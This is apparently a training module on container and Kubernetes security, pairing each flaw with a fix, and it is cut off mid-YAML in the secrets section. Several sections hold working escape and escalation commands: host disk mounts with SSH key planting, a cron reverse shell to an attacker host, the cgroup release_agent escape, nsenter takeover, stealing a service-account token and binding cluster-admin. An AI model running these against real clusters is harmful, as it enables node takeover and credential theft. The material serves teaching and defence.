# Module 14 — Containers & Kubernetes Security

> You ship containers every day, and `docker run` feels like a tiny VM. It isn't. A container is **an ordinary Linux process** with a different view of the system (namespaces), resource limits (cgroups), fewer privileges (capabilities, seccomp, LSMs) and a layered filesystem. Every one of those can be switched off with a single YAML field (`privileged: true`, `hostPath: /`, `hostPID: true`), and then the "container" is root on the node. Kubernetes adds a powerful API on top: anyone who can create a pod can usually choose which identity it runs as and which host resources it mounts. This module shows you the mechanisms from the kernel up, how attackers escape containers and climb RBAC to cluster-admin, and the guardrails (Pod Security, admission control, NetworkPolicy, runtime detection) that make a cluster defensible.

## Learning objectives

- **Explain** what a container is in kernel terms: the 8 namespace types, cgroups v2, capabilities, seccomp-bpf, AppArmor/SELinux, and overlayfs. Demonstrate each with `unshare`, `nsenter` and `/proc`.
- **Exploit** the classic container escapes (privileged, `docker.sock`, `hostPath: /`, `CAP_SYS_ADMIN` + cgroup v1 `release_agent`, `hostPID` + `nsenter`) and **explain** which isolation layer each bypasses.
- **Harden** images: minimal or distroless bases, non-root numeric `USER`, no secrets in layers, digest pinning, scanning (Trivy/Grype), SBOMs, and signing (cosign/Sigstore).
- **Map** Kubernetes architecture (API server, etcd, kubelet, controllers, ServiceAccount tokens) to its attack surface.
- **Find** RBAC privilege-escalation paths (`create pods`, `escalate`/`bind`, `impersonate`, `secrets`, `nodes/proxy`, `serviceaccounts/token`) with a graph analyzer, and **patch** them.
- **Enforce** Pod Security Standards and custom admission policy (PSA, Kyverno, Gatekeeper, ValidatingAdmissionPolicy) that fails closed.
- **Design** NetworkPolicy, secrets management, multi-tenancy, and runtime detection (Falco, Tetragon/eBPF).
- **Apply** a cluster hardening checklist and verify it with kubeaudit, kube-bench and kube-hunter on kind.

## Prerequisites

- **Module 03** (Linux internals: processes, users, capabilities, namespaces), Module 12 (supply chain), Module 13 (IAM: node and pod cloud credentials).
- Python 3.10+. Lab 14a uses PyYAML (its `test.sh` creates a venv if needed).
- Optional, for the real-cluster sections: Docker or Podman, `kind`, `kubectl`, `kubeaudit`, `kube-hunter`, `trivy`.

---

## 1. Mental model: a container is a process with a costume

```
 ┌──────────────────────────────── one Linux kernel (shared!) ─────────────────────────────────┐
 │                                                                                            │
 │  host PID 1 (systemd)    kubelet    containerd ── containerd-shim ── runc (exits after setup)│
 │                                                        │                                   │
 │                                         ┌──────────────▼───────────────┐                   │
 │                                         │ "container" = PID 4242 on host│                   │
 │                                         │  sees itself as PID 1         │                   │
 │   namespaces ─────────────────────────► │  mnt  : overlayfs rootfs      │                   │
 │   (what it can SEE)                     │  pid  : own process tree      │                   │
 │                                         │  net  : own veth, IP, routes  │                   │
 │                                         │  uts, ipc, cgroup, (user), (time)                 │
 │   cgroups v2 ─────────────────────────► │  cpu.max, memory.max, pids.max│                   │
 │   (how much it can USE)                 │                               │                   │
 │   capabilities ───────────────────────► │  14 of ~41 caps (docker default)                  │
 │   seccomp-bpf ────────────────────────► │  ~44 syscalls blocked         │                   │
 │   AppArmor / SELinux ─────────────────► │  MAC profile (docker-default / container_t)       │
 │   (what it can DO)                      │  uid 0 inside == uid 0 outside (no userns!)       │
 │                                         └───────────────────────────────┘                   │
 └────────────────────────────────────────────────────────────────────────────────────────────┘
```

The SWE bridge: think of each isolation mechanism as an **independent authorization check** in the kernel. A container escape is like an authz bypass in your API. You don't need to defeat every check, just find the one that was disabled (by `privileged: true`) or the one with a bug (a kernel CVE). And because **all containers share one kernel**, a kernel bug is a bug in every container's boundary at once. That is why VMs (and gVisor/Kata) remain the stronger boundary.

> **Interview tip:** If asked "are containers a security boundary?", the precise answer is: they're a *defense-in-depth* boundary of configurable strength. With default Docker settings, non-root, seccomp and no extra capabilities they stop a lot, but they share the kernel. For hostile multi-tenancy (running customer code) use a sandbox (gVisor, Kata, Firecracker) or separate VMs.

---

## 2. What a container really is

### 2.1 Namespaces: what a process can see

| Namespace | Flag | Isolates | Escape-relevant fact |
|---|---|---|---|
| mount | `CLONE_NEWNS` | mount table, rootfs | `hostPath` or a privileged `mount /dev/sda1` re-exposes the host FS |
| PID | `CLONE_NEWPID` | process IDs | `hostPID: true` shows host processes; with `CAP_SYS_PTRACE` you can read their memory and `environ`; with `CAP_SYS_ADMIN` too (in practice `privileged`) you can `nsenter -t 1` |
| network | `CLONE_NEWNET` | interfaces, routes, iptables, ports | `hostNetwork: true` exposes node-local services (kubelet, 127.0.0.1 admin ports, cloud metadata) |
| UTS | `CLONE_NEWUTS` | hostname | mostly cosmetic |
| IPC | `CLONE_NEWIPC` | SysV IPC, POSIX mqueues | `hostIPC: true` gives access to host shared memory |
| user | `CLONE_NEWUSER` | UID/GID mapping | **Off by default** in Docker and Kubernetes (K8s `hostUsers: false` is beta). Without it, container root = host UID 0 |
| cgroup | `CLONE_NEWCGROUP` | view of the cgroup tree | hides host cgroup paths |
| time | `CLONE_NEWTIME` | boot/monotonic clocks | rarely relevant |

Try it yourself (Module 03 builds on this):
```bash
sudo unshare --pid --fork --mount-proc --uts --net bash   # a "container" with no image
ps aux            # only bash and ps
hostname evil     # doesn't change the host's hostname
ls -l /proc/$$/ns # namespace inode numbers; compare with the host's /proc/1/ns
# from the host, enter a running container's namespaces:
sudo nsenter --target <container-host-pid> --mount --uts --ipc --net --pid -- sh
```

### 2.2 cgroups: how much it can use

cgroups v2 limit CPU (`cpu.max`), memory (`memory.max`, OOM kill), PIDs (`pids.max`, which stops fork bombs) and I/O. In Kubernetes, `resources.limits` become cgroup settings. Without limits, one compromised or buggy pod can starve the node (DoS), so set `LimitRange` and `ResourceQuota` per namespace. Historically cgroup **v1** also gave us an escape primitive: `release_agent` (see §4).

### 2.3 Capabilities: root split into ~41 pieces

Root's powers are split into capabilities. Docker and containerd grant a default subset:
```
CHOWN DAC_OVERRIDE FOWNER FSETID KILL SETGID SETUID SETPCAP NET_BIND_SERVICE NET_RAW
SYS_CHROOT MKNOD AUDIT_WRITE SETFCAP
```
Notably **not** granted: `SYS_ADMIN` ("the new root": mount, many namespace ops, BPF in older kernels), `SYS_PTRACE`, `SYS_MODULE`, `NET_ADMIN`, `DAC_READ_SEARCH`, `SYS_RAWIO`. Check a process: `grep Cap /proc/self/status | capsh --decode=<hex>`. Best practice is `capabilities: {drop: ["ALL"]}` and add back only `NET_BIND_SERVICE` if needed. `NET_RAW` (in the default set) enables ARP and DNS spoofing on the pod network, which is one more reason to drop ALL.

### 2.4 seccomp: which syscalls

seccomp-bpf attaches a BPF filter that inspects each syscall number and arguments. The runtime default profile blocks around 44 syscalls, including `kexec_load`, `init_module`, `open_by_handle_at` (the "shocker" escape), `keyctl`, `add_key`, `bpf`, `perf_event_open`, `userfaultfd` (unprivileged), `unshare`/`clone` with namespace flags (unless `CAP_SYS_ADMIN`), and `mount`. **Kubernetes does not apply it by default:** pods are `Unconfined` unless you set `seccompProfile: {type: RuntimeDefault}` or enable the kubelet's `--seccomp-default`. That one line cuts off the syscalls most kernel exploits need (e.g. CVE-2022-0185 needed `unshare(CLONE_NEWUSER)`).

### 2.5 LSMs: AppArmor and SELinux

Mandatory access control applies even to root. Docker's `docker-default` AppArmor profile denies writes to `/proc/sys`, `/sys`, mounting and so on. On SELinux hosts (OpenShift, RHEL), containers run as `container_t` with MCS labels (`s0:c123,c456`) so container A can't read container B's files even as root. `privileged: true` disables both.

### 2.6 overlayfs: the image filesystem

```
 container view (merged)            /app/server.js  /etc/passwd  /tmp/x
          ▲
 upperdir   (rw, per-container)                                   /tmp/x
 lowerdir 3 (image layer: COPY src)   /app/server.js
 lowerdir 2 (image layer: RUN apt)                  /etc/passwd'
 lowerdir 1 (base image)                            /etc/passwd
 deleting a lower file writes a "whiteout" (char device 0:0, or .wh.<name> in the tar) in a higher layer
```
Every layer is an independent tarball in the registry. **Deleting a file in a later layer doesn't remove it from the earlier one.** Lab 14c recovers an AWS key and an SSH key that way.

---

## 3. Image security

### How it works

An image is a manifest pointing to a config (env, user, entrypoint, history) and an ordered list of layer tarballs, all content-addressed by SHA-256. A tag (`:1.4`, `:latest`) is a **mutable pointer**. A digest (`@sha256:...`) is immutable.

### How it breaks

1. **Fat base images** (`ubuntu`, `node:latest`) ship shells, package managers, compilers and hundreds of CVEs. An RCE gets a full toolbox.
2. **Running as root** (no `USER`). Combined with any escape primitive, container root is host root.
3. **Secrets in layers, ENV or build ARGs.** Readable by anyone who can pull.
4. **Mutable tags.** `FROM node:latest` changes under you, and a compromised upstream tag is a supply-chain attack (Module 12).
5. **Unverified remote code at build time**: `curl | sh`, `ADD https://...` without checksum.

Vulnerable (Lab 14c `vulnerable/Dockerfile`):
```dockerfile
FROM node:latest
ARG NPM_TOKEN=...
ENV DB_PASSWORD=...
COPY . /app
RUN echo "//registry.npmjs.org/:_authToken=${NPM_TOKEN}" > .npmrc && npm ci && rm -f .npmrc
RUN rm -f /app/.env /app/deploy_key
RUN curl -fsSL https://example.com/get-agent.sh | sh
CMD ["node", "server.js"]
```

### Exploit

```bash
docker history --no-trunc img | grep NPM_TOKEN               # build arg recorded in history
docker inspect img --format '{{json .Config.Env}}'           # DB_PASSWORD in config
docker save img | tar -x -C out && for l in out/blobs/sha256/*; do tar -tf $l 2>/dev/null | grep -q app/.env && tar -xOf $l app/.env; done
```
Lab 14c's `exploit/layer_forensics.py` simulates this end to end and reports 6 secret findings (4 distinct secrets: the AWS key, the SSH key, the npm token and the DB password).

### Patched

```dockerfile
# syntax=docker/dockerfile:1.7
FROM node:20.17-bookworm-slim@sha256:<digest> AS build
WORKDIR /src
COPY package.json package-lock.json ./
RUN --mount=type=secret,id=npmrc,target=/root/.npmrc npm ci --omit=dev
COPY src/ ./src/
FROM gcr.io/distroless/nodejs20-debian12:nonroot@sha256:<digest>
COPY --from=build --chown=65532:65532 /src /app
USER 65532:65532
CMD ["src/server.js"]
```
plus a **default-deny `.dockerignore`** (`*`, then `!package.json`, `!src/`).

### Why the patch works

- Secret mounts are a tmpfs visible to one `RUN` step and are never written to a layer or history.
- Multi-stage builds ship only the final stage.
- Distroless has no shell or package manager.
- A numeric non-root UID lets Kubernetes `runAsNonRoot` verify it.
- Digests make builds reproducible. Pair them with automated digest bumps (Renovate) so you don't pin old CVEs forever.

### Scanning, SBOMs and signing

```bash
trivy image --scanners vuln,secret,misconfig --severity HIGH,CRITICAL --exit-code 1 ghcr.io/acme/api@sha256:...
grype ghcr.io/acme/api@sha256:... --fail-on high
syft ghcr.io/acme/api@sha256:... -o cyclonedx-json > sbom.json
cosign sign --yes ghcr.io/acme/api@sha256:...              # keyless: OIDC identity → Fulcio cert → Rekor log
cosign verify ghcr.io/acme/api@sha256:... \
  --certificate-identity-regexp '^https://github.com/acme/api/.github/workflows/release.yml@refs/heads/main$' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
```
Then **enforce at admission**: only signed images from your pipeline, by digest (Kyverno `verifyImages`, Sigstore policy-controller, Ratify + Gatekeeper). Scanning finds known CVEs. Signing proves **provenance**: that this image is the one your CI built from your repo.

> **Pitfall:** "Zero CVEs" in a scanner doesn't mean secure. Scanners match package metadata. They miss vulnerable code copied without a package manager, and they report CVEs in packages that are never loaded. Prioritize by reachability and exposure (internet-facing, privileged), not by count.

---

## 4. Container escapes

Each escape below is shown as **vulnerable config → exploit → patched config → why**. Lab 14b's webhook rejects every one of them.

### 4.1 `privileged: true`

**Mechanism:** It disables seccomp, AppArmor/SELinux, grants all capabilities, and exposes all host devices (`/dev/sda`, `/dev/mem`), with writable `/sys` and `/proc/sys`.

```yaml
securityContext: { privileged: true }
```
```bash
# inside the pod
fdisk -l                          # host disks are visible
mkdir /h && mount /dev/sda1 /h    # or nvme0n1p1
chroot /h bash                    # you are root on the node's filesystem
echo 'ssh-ed25519 AAAA... attacker' >> /h/root/.ssh/authorized_keys
cat /h/var/lib/kubelet/pki/kubelet-client-current.pem   # kubelet's credentials → node identity
```
**Patched:** `privileged: false` (default), enforced by PSA `baseline`/`restricted`. Legitimate needs (CNI, CSI drivers, some monitoring) go in a dedicated, locked-down namespace with tightly controlled RBAC.

### 4.2 Mounted `docker.sock` / `containerd.sock`

**Mechanism:** The runtime socket is an API that creates containers as root. Access to it = root on the host, with no kernel bug needed.

```yaml
volumes: [ { name: s, hostPath: { path: /var/run/docker.sock } } ]
```
```bash
docker -H unix:///var/run/docker.sock run --rm -it --privileged --pid=host -v /:/h alpine chroot /h sh
# containerd: ctr -a /run/containerd/containerd.sock run --privileged --mount type=bind,src=/,dst=/h,options=rbind ...
```
**Patched:** never mount runtime sockets into workloads. CI that needs builds uses rootless BuildKit, Kaniko or a remote builder.

### 4.3 `hostPath` mounts

**Mechanism:** It bind-mounts a host directory into the container. Writable `/`, `/etc`, `/root`, `/var/lib/kubelet` or `/etc/kubernetes/manifests` are each a takeover. For example, write a static pod manifest and the kubelet runs it privileged. Even **read-only** `/var/log` has been abused: a symlink in a pod's log directory made the kubelet follow it and read host files.

```yaml
volumes: [ { name: host, hostPath: { path: / } } ]
containers: [ { volumeMounts: [ { name: host, mountPath: /host } ] } ]
```
```bash
chroot /host /bin/bash
echo '* * * * * root bash -c "bash -i >& /dev/tcp/attacker/4444 0>&1"' > /host/etc/cron.d/x
```
**Patched:** no `hostPath` (PSA `baseline` forbids it). Use `emptyDir`, PVCs, `configMap`/`secret`/`projected` volumes, or CSI drivers.

### 4.4 `CAP_SYS_ADMIN` and the cgroup v1 `release_agent` escape

**Mechanism:** On cgroup v1, when the last process in a cgroup with `notify_on_release=1` exits, the kernel runs the path in `release_agent` **as root in the host's namespaces**. With `CAP_SYS_ADMIN` (and no AppArmor/seccomp blocking `mount`) a container can mount a cgroup hierarchy and set it. This is the escape published by Felix Wilhelm (2019). CVE-2022-0492 later showed that the kernel didn't check `CAP_SYS_ADMIN` in the *initial* user namespace, so it could work even without it in some configurations.

```bash
# inside a container with CAP_SYS_ADMIN, no seccomp/AppArmor, cgroup v1
d=$(mktemp -d); mount -t cgroup -o rdma cgroup $d; mkdir $d/x
echo 1 > $d/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)       # container rootfs path on the host
echo "$host_path/cmd" > $d/release_agent
printf '#!/bin/sh\nps aux > %s/output\n' "$host_path" > /cmd; chmod +x /cmd
sh -c "echo \$\$ > $d/x/cgroup.procs"    # process exits → kernel runs /cmd on the HOST
cat /output
```
**Patched:** drop ALL capabilities, keep seccomp `RuntimeDefault` (which blocks `mount` without the capability) and AppArmor, and use cgroup v2 nodes (no `release_agent`).

### 4.5 `hostPID` (+ root / `CAP_SYS_PTRACE`)

```yaml
spec: { hostPID: true, containers: [ { securityContext: { privileged: true } } ] }
```
```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash   # PID 1 is the host's init
cat /proc/<pid-of-other-container>/environ                   # secrets of every container on the node
```
**Patched:** `hostPID/hostIPC/hostNetwork: false` (PSA `baseline`).

### 4.6 Kernel and runtime vulnerabilities

Even a perfectly configured container shares the kernel:
- **Dirty COW** (CVE-2016-5195) and **Dirty Pipe** (CVE-2022-0847): write to read-only files, such as overwriting a setuid binary or `runc` itself.
- **CVE-2022-0185** (fsconfig heap overflow): reachable from an unprivileged user namespace, blocked by seccomp `RuntimeDefault`.
- **runc CVE-2019-5736:** a malicious container overwrote the host `runc` binary via `/proc/self/exe`.
- **runc CVE-2024-21626 ("Leaky Vessels"):** a leaked file descriptor let `WORKDIR /proc/self/fd/7` give a container the host filesystem as its working directory, from merely **running a malicious image**.

**Mitigations:** patch nodes and runtimes quickly (immutable node images, auto-upgrade), use seccomp `RuntimeDefault` everywhere, run as non-root with `allowPrivilegeEscalation: false` (which sets `no_new_privs`), enable user namespaces (`hostUsers: false`) where supported, and sandbox untrusted code with gVisor (`runsc`, a user-space kernel) or Kata/Firecracker (microVMs) via `RuntimeClass`.

> **In production:** Escapes are usually *configuration*, not kernel 0-days. In real incidents the attacker is typically a compromised workload with `privileged`, `hostPath` or a mounted socket, or with RBAC to create such a pod. Fix configuration first.

---

## 5. Kubernetes architecture as an attack surface

```
                       ┌─────────────────────────── control plane ────────────────────────────┐
 kubectl / CI / pods ─►│ kube-apiserver :6443  authn → authz (RBAC/Node/Webhook) → admission  │
 (tokens, certs, OIDC) │      │  (mutating → validating webhooks, PSA, VAP)  → etcd          │
                       │      ▼                                                               │
                       │ etcd :2379/2380  ← ALL cluster state incl. Secrets (base64, not      │
                       │                    encrypted unless EncryptionConfiguration)         │
                       │ controller-manager (holds powerful SA tokens), scheduler, cloud-ctrl │
                       └──────────────────────────────▲───────────────────────────────────────┘
                                                      │ node credentials (NodeRestriction)
 ┌───────────────────────────────── worker node ──────┴────────────────────────────────────────┐
 │ kubelet :10250 (HTTPS API: /pods /exec /run /logs /portForward)   :10255 read-only (legacy) │
 │ containerd socket   kube-proxy / CNI (iptables/eBPF)   cloud IMDS 169.254.169.254 (Module 13)│
 │ pods: /var/run/secrets/kubernetes.io/serviceaccount/{token,ca.crt,namespace}                 │
 └──────────────────────────────────────────────────────────────────────────────────────────────┘
```

| Component | Attack | Control |
|---|---|---|
| API server | Anonymous access (`--anonymous-auth`), `system:anonymous`/`system:unauthenticated` bindings, exposed to the internet | Private endpoint or authorized networks; no RBAC for anonymous; OIDC for humans; audit logging |
| etcd | Anyone reaching 2379 with a client cert (or no TLS) reads every Secret | mTLS between apiserver and etcd only; firewall; **encryption at rest** with a KMS provider |
| kubelet | `--anonymous-auth=true` + `--authorization-mode=AlwaysAllow` → `curl -k https://node:10250/run/<ns>/<pod>/<c> -d cmd=id` (unauthenticated RCE on every pod) | `anonymous-auth=false`, `authorization-mode=Webhook`, read-only port 0; managed services do this |
| ServiceAccount tokens | Every pod gets a token by default; RCE in a pod = API access as its SA | `automountServiceAccountToken: false` when not needed; minimal RBAC; bound projected tokens (audience + expiry + pod-bound) |
| Cloud metadata | Pod → node's IMDS → node IAM role (Module 13) | IMDSv2 hop limit 1, NetworkPolicy egress deny to 169.254.169.254, IRSA/EKS Pod Identity / GKE Workload Identity per pod |
| Admission webhooks | `failurePolicy: Ignore` + DoS the webhook → policy off; whoever can edit webhook configs can disable policy | `failurePolicy: Fail`, HA webhooks, RBAC on `*webhookconfigurations`, prefer in-process VAP/PSA |
| Dashboard / Tiller (legacy) | Exposed admin UIs with cluster-admin SAs (Tesla's 2018 cryptojacking) | Don't expose; no cluster-admin SAs for UIs |

### ServiceAccount tokens: legacy vs bound

```
 legacy (≤1.23 auto-created; still possible manually):  Secret type kubernetes.io/service-account-token
   JWT {iss: kubernetes/serviceaccount, sub: system:serviceaccount:ns:sa}   ← NO exp, NO audience, never rotates
 bound (TokenRequest API, projected volume, default since 1.22 for pods):
   JWT {aud: ["https://kubernetes.default.svc"], exp: +1h (kubelet refreshes),
        kubernetes.io: {namespace, serviceaccount, pod: {name, uid}, node: {...}}}   ← invalid once the pod is deleted
```
Since 1.24 legacy token Secrets aren't auto-created, and since 1.30 unused ones are cleaned up automatically. Any you find (`kubectl get secrets -A --field-selector type=kubernetes.io/service-account-token`) are long-lived credentials to migrate away from. Lab 14a has one.

Note that `exp: +1h` is the refresh cycle, not always the hard limit: for backward compatibility the API server by default (`--service-account-extend-token-expiration`) gives the tokens it auto-mounts into pods an extended lifetime (up to a year) and only warns when a stale one is used. The pod binding still applies.

---

## 6. RBAC and privilege escalation

### How it works

RBAC is **allow-only** (no deny rules). A `Role` (namespaced) or `ClusterRole` lists rules `{apiGroups, resources, verbs, resourceNames}`. A `RoleBinding` grants a role **within one namespace**, and a `ClusterRoleBinding` grants it **cluster-wide**. Subjects are Users, Groups (`system:authenticated`, `system:serviceaccounts:<ns>`, `system:masters`) and ServiceAccounts. Note that `list` and `watch` on secrets **return the secret values**, not just names.

The API server prevents simple escalation: you can't create or update a Role or binding granting permissions you don't hold, **unless** you have the `escalate` verb (on roles) or `bind` (on the referenced role).

### How it breaks: the dangerous permissions

| Permission | Why it equals more power |
|---|---|
| `create pods` (or create/patch Deployments, DaemonSets, Jobs, CronJobs, StatefulSets, ReplicaSets) | Run as **any SA in the namespace** (`serviceAccountName`). If admission allows it: privileged/hostPath, so **node root**, and `nodeName` lets you choose the node (e.g. a control-plane node) |
| `get/list/watch secrets` | Read every secret value, including legacy SA tokens, so you become those SAs |
| `create serviceaccounts/token` | Mint a token for any SA in the namespace |
| `create pods/exec`, `pods/attach`, `pods/ephemeralcontainers` | Run commands in existing pods (and read their mounted tokens) |
| `bind` on (cluster)roles + create bindings | Bind `cluster-admin` to yourself |
| `escalate` + update roles | Add `*` to a role you hold |
| `impersonate` users/groups/SAs | `kubectl --as=admin --as-group=system:masters` |
| `nodes/proxy` | Talk to every kubelet's API through the API server (`/exec`, `/run`), bypassing admission and leaving thin audit trails |
| `update/patch nodes`, `nodes/status` | Taint/label manipulation to attract sensitive pods; with node credentials, worse |
| `approve` CSRs + `signers` | Issue client certs, e.g. for `system:masters` with some signers |
| `create/patch validatingwebhookconfigurations` / `mutatingwebhookconfigurations` | Disable policy, or mutate every pod to inject a sidecar |
| `*` on `*` | cluster-admin |

### Vulnerable (Lab 14a `vulnerable/cluster.yaml`, abbreviated)

```yaml
kind: Role
metadata: { name: frontend-self-manage, namespace: web }
rules:
- { apiGroups: [""], resources: ["pods"],    verbs: ["get","list","watch","create","delete"] }
- { apiGroups: [""], resources: ["secrets"], verbs: ["get","list"] }
---
kind: ClusterRole
metadata: { name: deployer }       # bound to SA web/deploy-bot, which has a legacy token Secret in `web`
rules:
- { apiGroups: ["rbac.authorization.k8s.io"], resources: ["clusterrolebindings","rolebindings"], verbs: ["create","update"] }
- { apiGroups: ["rbac.authorization.k8s.io"], resources: ["clusterroles"], verbs: ["bind"] }
```
The `web` namespace has no Pod Security labels.

### Exploit

From RCE in the internet-facing frontend pod:
```bash
T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
K="kubectl --token=$T --server=https://kubernetes.default.svc --insecure-skip-tls-verify"
$K auth can-i --list -n web
# Path 1 → NODE
$K -n web apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata: { name: debug, namespace: web }
spec:
  hostPID: true
  containers: [ { name: x, image: busybox, command: ["nsenter","-t","1","-m","-u","-i","-n","-p","--","sh","-c","sleep 1d"],
                  securityContext: { privileged: true } } ]
EOF
# Path 2 → CLUSTER-ADMIN: steal deploy-bot's legacy token, then bind cluster-admin
D=$($K -n web get secret deploy-bot-token -o jsonpath='{.data.token}' | base64 -d)
kubectl --token=$D create clusterrolebinding pwn --clusterrole=cluster-admin --serviceaccount=web:deploy-bot
```
Lab 14a's exploit (`exploit/escalate.py`, payloads omitted) prints both paths:
```
[+] sa:web/frontend -> NODE
      sa:web/frontend --[create pods in web; namespace PSA enforce='privileged' -> ...]--> NODE
[+] sa:web/frontend -> CLUSTER-ADMIN
      sa:web/frontend --[create pods in web with serviceAccountName=deploy-bot ...]--> sa:web/deploy-bot
      sa:web/deploy-bot --[create clusterrolebinding to cluster-admin (has 'bind' on clusterroles)]--> CLUSTER-ADMIN
```

### Patched

```yaml
kind: Namespace
metadata:
  name: web
  labels: { pod-security.kubernetes.io/enforce: restricted, pod-security.kubernetes.io/enforce-version: latest }
---
kind: Role
metadata: { name: frontend-read-config, namespace: web }
rules:
- { apiGroups: [""], resources: ["configmaps"], resourceNames: ["frontend-config"], verbs: ["get","watch"] }
---
# deploy-bot: moved to ns `ci`, no token Secret, namespaced Role in `web`: deployments/configmaps/services only
```

### Why the patch works

The frontend identity has no edge left: no pods, no secrets, no RBAC verbs. PSA `restricted` removes the pod → NODE edge for **anyone** who can create pods in `web`, so the next RBAC mistake degrades to "run code as another low-privilege SA" instead of node takeover. The legacy token is gone, and the deployer can't touch RBAC.

### Detect it in production

Kubernetes audit logs (a policy at `RequestResponse` level for pods, bindings, secrets and webhook configs):
- `create clusterrolebindings` where `roleRef.name=cluster-admin`.
- `create pods` with `privileged`, `hostPID`, or a `hostPath` of `/`, `/etc`, `/var/run/*.sock`.
- `get/list secrets` by ServiceAccounts that never did it before.
- `pods/exec` by humans in production namespaces.
- `create serviceaccounts/token` for SAs other than the caller.
- Any `impersonate`.
- Tools: `kubectl who-can`, `rbac-tool`, KubiScan and `rbac-police` for posture. Falco's k8s audit plugin for real time.

---

## 7. Pod Security Standards and admission control

### Pod Security Standards (PSS) and Pod Security Admission (PSA)

PodSecurityPolicy was removed in 1.25. Its replacement is three **standards** enforced by the built-in **PSA** controller via namespace labels:

| Level | Intent | Key restrictions |
|---|---|---|
| `privileged` | unrestricted (system namespaces) | none |
| `baseline` | blocks known escalations, minimal friction | no privileged, no host namespaces, no hostPath, no hostPort, no capabilities added beyond a short allowlist (the Docker defaults minus `NET_RAW`; nothing has to be dropped), no unsafe sysctls, AppArmor/SELinux not loosened, `/proc` mount default |
| `restricted` | hardened best practice | baseline + `runAsNonRoot: true`, `allowPrivilegeEscalation: false`, `capabilities.drop: [ALL]` (only `NET_BIND_SERVICE` may be added), `seccompProfile` `RuntimeDefault`/`Localhost`, restricted volume types |

```bash
kubectl label ns web pod-security.kubernetes.io/enforce=restricted \
                     pod-security.kubernetes.io/warn=restricted pod-security.kubernetes.io/audit=restricted
# dry-run what would break across the cluster:
kubectl label --dry-run=server --overwrite ns --all pod-security.kubernetes.io/enforce=baseline
```
PSA checks **Pods**. Workload objects (Deployments) only get `warn`/`audit` messages, and their failing pods show up as ReplicaSet events. Roll out `audit` + `warn` first.

### Custom admission: when PSA isn't enough

Use a policy engine for rules PSS doesn't cover: allowed registries, signed images, required labels, no `:latest`, `automountServiceAccountToken: false` by default, ingress host uniqueness, and blocking `nodeName`.

Lab 14b's vulnerable webhook shows how hand-written admission fails:
```python
for c in spec.get("containers", []):                       # initContainers / ephemeralContainers ignored
    if sc.get("runAsUser") == 0: deny                       # pod-level runAsUser & image default root ignored
for v in spec.get("volumes", []):
    if "hostPath" in v and v["hostPath"].get("path") == "/": deny   # /etc, //, docker.sock pass
except Exception: allowed = True                            # fails OPEN
if namespace == "kube-system": allowed = True               # in-policy exemption
```
Patched (excerpt):
```python
containers = spec.containers + spec.initContainers + spec.ephemeralContainers
non_root = sc.get("runAsNonRoot", psc.get("runAsNonRoot"))   # effective value: container overrides pod
if non_root is not True: deny
if any("hostPath" in v for v in volumes): deny
except Exception: allowed = False                            # fail CLOSED
```
And register it with `failurePolicy: Fail`, exemptions only via `namespaceSelector`, and `pods/ephemeralcontainers` included in the rules.

| Engine | Language | Runs | Strengths |
|---|---|---|---|
| **PSA** | built-in levels | in-process | zero ops; covers the escape fields |
| **ValidatingAdmissionPolicy** (GA 1.30) | CEL | in-process | no webhook availability risk; good for simple field rules |
| **Kyverno** | YAML patterns, CEL | webhook | readable, mutate + generate + `verifyImages`, background scans |
| **OPA Gatekeeper** | Rego | webhook | powerful, shared Rego with other OPA uses, audit of existing objects |

> **Pitfall:** Admission control only sees objects that pass through the API server. Static pods (manifests in `/etc/kubernetes/manifests` on a node) and containers started directly on the runtime bypass it. That's why `hostPath` write access to those directories is game over.

---

## 8. NetworkPolicy

### How it works

By default **every pod can talk to every pod** in the cluster, and to anything the node can reach (including cloud metadata). A `NetworkPolicy` selects pods. As soon as a pod is selected for a direction (`Ingress`/`Egress`), only explicitly allowed traffic in that direction is permitted. Enforcement is done by the **CNI** (Calico, Cilium, etc.). With a CNI that doesn't support it (e.g. plain flannel), policies are silently ignored.

### Vulnerable: no policies

A compromised frontend pod can reach Redis in another namespace, the Kubernetes API, and `169.254.169.254`.

### Patched

```yaml
# 1. default deny in every namespace
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: default-deny, namespace: web }
spec: { podSelector: {}, policyTypes: [Ingress, Egress] }
---
# 2. allow DNS
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: allow-dns, namespace: web }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to: [ { namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: kube-system } },
            podSelector: { matchLabels: { k8s-app: kube-dns } } } ]
    ports: [ { protocol: UDP, port: 53 }, { protocol: TCP, port: 53 } ]
---
# 3. frontend → api only, and the ingress controller → frontend
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: frontend, namespace: web }
spec:
  podSelector: { matchLabels: { app: frontend } }
  policyTypes: [Ingress, Egress]
  ingress:
  - from: [ { namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: ingress-nginx } } } ]
    ports: [ { port: 8080 } ]
  egress:
  - to: [ { namespaceSelector: { matchLabels: { kubernetes.io/metadata.name: api } },
            podSelector: { matchLabels: { app: api } } } ]
    ports: [ { port: 8443 } ]
```
Egress to `0.0.0.0/0` should use `ipBlock` with `except: [169.254.169.254/32, 10.0.0.0/8, ...]` if you must allow internet egress.

### Why it works, and what it doesn't cover

It limits lateral movement and exfiltration paths. It's L3/L4 only (IP/port), not identity. Pods with `hostNetwork: true` bypass it. Use Cilium/Calico L7 policies or a service mesh (mTLS + AuthorizationPolicy, Module 15) for identity-aware rules, and FQDN egress policies for "only api.stripe.com".

---

## 9. Secrets

### How it works and how it breaks

- A `Secret` is **base64**, not encrypted. Without `EncryptionConfiguration`, etcd stores it in plaintext, and so do etcd backups.
- RBAC `get` on one secret by name is fine. `list`/`watch` on secrets returns **all values** in the namespace.
- Mounting as **env vars** leaks into crash dumps, `/proc/<pid>/environ`, child processes and error trackers. Files (volumes) can be rotated in place and are less leaky.
- Anyone who can **create pods** in a namespace can mount any secret in that namespace. RBAC on secrets alone isn't the boundary, the namespace is.

### Patched practices

```yaml
# kube-apiserver --encryption-provider-config
apiVersion: apiserver.config.k8s.io/v1
kind: EncryptionConfiguration
resources:
- resources: ["secrets"]
  providers:
